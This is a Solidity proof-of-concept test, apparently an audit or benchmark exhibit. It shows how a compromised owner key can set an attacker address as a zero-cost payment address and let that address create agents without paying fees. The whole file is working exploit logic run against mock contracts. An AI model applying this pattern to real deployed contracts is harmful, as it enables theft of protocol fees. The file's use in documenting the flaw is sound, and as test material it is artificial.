// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_432_L01_r3 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xA77AC);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Owner (compromised key) configures attacker EOA as a zero-cost payment address.
        blueprint.addPaymentAddress(attacker);
        blueprint.setCreateAgentTokenCost(attacker, 0);

        uint256 beforeCount = blueprint.totalDeploymentRequest();
        uint256 feeBefore = mockToken.balanceOf(blueprint.feeCollectionWalletAddress());

        vm.startPrank(attacker);
        for (uint256 i = 1; i <= 3; i++) {
            bytes32 pid = bytes32(i);
            blueprint.createAgentWithToken(
                pid,
                "base64Proposal",
                address(0),
                "https://server.example",
                attacker
            );
        }
        vm.stopPrank();

        uint256 afterCount = blueprint.totalDeploymentRequest();
        uint256 feeAfter = mockToken.balanceOf(blueprint.feeCollectionWalletAddress());

        assertEq(afterCount - beforeCount, 3, "attacker did not mint free agents");
        assertEq(feeAfter, feeBefore, "attacker paid tokens unexpectedly");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request recorded");
    }
}
